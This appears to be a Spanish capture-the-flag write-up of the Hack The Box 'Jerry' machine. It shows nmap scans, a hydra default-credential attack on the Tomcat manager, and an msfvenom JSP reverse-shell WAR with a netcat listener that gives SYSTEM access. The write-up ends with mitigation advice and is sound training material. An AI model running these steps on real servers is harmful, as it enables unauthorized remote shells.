---
titulo: "Jerry"
fecha: 2026-10-14
plataforma: htb
so: windows
dificultad: Easy
estado: pendiente
tecnicas: [tomcat, credenciales-por-defecto, war-malicioso]
herramientas: [nmap, msfvenom]
---

# Jerry

## Resumen

Servidor Apache Tomcat cuyo panel de gestión usa credenciales por defecto. Con ellas se despliega un `.war` malicioso que da una shell con privilegios de `SYSTEM`, ya que Tomcat corre como servicio.

## Índice
1. [Reconocimiento](#1-reconocimiento)
2. [Enumeración](#2-enumeración)
3. [Explotación](#3-explotación)
4. [Postexplotación](#4-postexplotación)
5. [Mitigación](#mitigación)
6. [Qué he aprendido](#qué-he-aprendido)

---

## 1. Reconocimiento

Comprobamos que la máquina está activa:

```bash
ping -c 4 10.129.75.155
```

> **Nota:** el `TTL=128` de la respuesta ya nos dice que el host es **Windows** (Linux suele responder con `TTL=64`). Es una primera pista del sistema operativo antes de escanear nada.

---

## 2. Enumeración

### 2.1 Escaneo de puertos

```bash
mkdir -p ~/HTB_machines/Jerry
nmap -p- --min-rate 5000 -T4 10.129.75.155 -oN ~/HTB_machines/Jerry/allports
```

> **Nota:** Aunque en HTB podríamos usar `-A --script vuln` directamente, en un entorno real sería demasiado agresivo. Hacerlo por partes es mejor práctica.

**Resultado:** puerto `8080` abierto como proxy HTTP.

```bash
nmap -p 8080 -sC -sV 10.129.75.155 -oN ~/HTB_machines/Jerry/targeted
```

**Resultado:** Apache Tomcat 7.0.88 con Coyote JSP engine 1.1. Versión antigua con configuración por defecto.

---

### 2.2 Identificación de vectores

Accedemos desde el navegador a `http://10.129.75.155:8080/`. Al pulsar **Manager App**, la página de error **401 Unauthorized** expone las credenciales de ejemplo:

| Campo | Valor |
|-------|-------|
| Usuario | `tomcat` |
| Password | `s3cret` |

> **Fallo crítico de configuración:** esa página `401.jsp` **no** filtra credenciales reales: muestra el *ejemplo* de la documentación de Tomcat (añadir el rol `manager-gui` a un usuario `tomcat` con contraseña `s3cret`). Por defecto, `tomcat-users.xml` no trae ningún usuario. El fallo de verdad es que el administrador copió ese ejemplo tal cual al fichero de configuración, dejando activas unas credenciales que cualquiera conoce.

En un entorno real probaríamos las credenciales por defecto de Tomcat. Para esto no se usa `rockyou`, sino una lista de pares usuario:contraseña por defecto, con hydra en modo combo (`-C`):

```bash
hydra -C /usr/share/seclists/Passwords/Default-Credentials/tomcat-betterdefaultpasslist.txt 10.129.75.155 -s 8080 http-get /manager/html
```

> **Alternativa:** el módulo `auxiliary/scanner/http/tomcat_mgr_login` de Metasploit hace exactamente lo mismo contra el panel del manager.

Una vez dentro del manager identificamos dos vectores:
- Panel con los contextos / aplicaciones desplegadas (`/`, `/docs`, `/examples`, `/manager`).
- Opción de **subir archivos WAR** → permite desplegar código Java arbitrario.

---

## 3. Explotación

Un archivo **WAR (Web Application Archive)** es un paquete ZIP con una aplicación web Java. Tomcat está diseñado para recibirlos y desplegarlos — metemos una reverse shell dentro.

> **¿Qué es una reverse shell?**  
> En lugar de conectarnos a la víctima, es ella quien se conecta a nosotros. Esto evita firewalls que bloqueen conexiones entrantes.

### Paso 1 — Generar el WAR malicioso

Antes de nada, comprobamos nuestra IP de la VPN de HTB:

```bash
ip -4 addr show tun0
```

```bash
msfvenom -p java/jsp_shell_reverse_tcp LHOST=10.10.15.39 LPORT=4444 -f war -o shell.war
```

| Flag | Descripción |
|------|-------------|
| `-p java/jsp_shell_reverse_tcp` | Payload Java compatible con Tomcat |
| `LHOST` | Nuestra IP de la VPN de HTB (`tun0`), **no** la de `eth0`/`wlan0` |
| `LPORT` | Puerto donde escucharemos |
| `-f war` | Formato WAR |
| `-o shell.war` | Archivo de salida |

### Paso 2 — Ponerse en escucha

```bash
nc -lvnp 4444
```

### Paso 3 — Subir el WAR

`http://10.129.75.155:8080/manager/html` → sección **WAR file to deploy** → seleccionamos `shell.war` → **Deploy**. Tomcat despliega la app y aparece como `/shell`.

### Paso 4 — Ejecutar la shell

```bash
curl http://10.129.75.155:8080/shell/
```

> El `curl` es el gatillo. El payload se conecta a nuestro `nc` y el curl quedará colgado mientras la shell esté activa — comportamiento esperado. También funciona desde el navegador.

---

## 4. Postexplotación

Como ya nos adelantaba el `TTL=128` del ping, estamos en **Windows**, así que a partir de la shell los comandos cambian:

| Linux | Windows |
|-------|---------|
| `ls` | `dir` |
| `cat archivo` | `type archivo` |
| `pwd` | `cd` |

Comprobamos privilegios:

```bash
whoami
# PEGAR OUTPUT
```

> Tomcat en Windows suele correr con privilegios elevados. En esta máquina **no es necesario escalar privilegios**.

Navegamos a las flags:

```bash
type "C:\Users\Administrator\Desktop\flags\2 for the price of 1.txt"
# PEGAR OUTPUT
```

> Jerry tiene una particularidad: ambas flags están en un único archivo.

### Flags

| | Hash |
|-|------|
| Usuario | `[censurada]` |
| Administrador | `[censurada]` |

---

## Mitigación

Cambiar siempre las credenciales por defecto del panel de gestión de Tomcat y usar contraseñas robustas. Restringir el acceso a `/manager` por IP. Ejecutar Tomcat con una cuenta de servicio de privilegios mínimos, no como `SYSTEM`.

Limpieza post-explotación: en un pentest real hay que hacer `undeploy` de la aplicación `/shell` desde el manager (o borrar el `.war`) una vez terminada la prueba, y dejarlo documentado para no abandonar una puerta trasera en el sistema del cliente.

## Qué he aprendido

PENDIENTE

---

*Write-up por [ph4n3s](https://github.com/phanesopenyoureyes) — seguiré mejorando conforme aprenda más.*

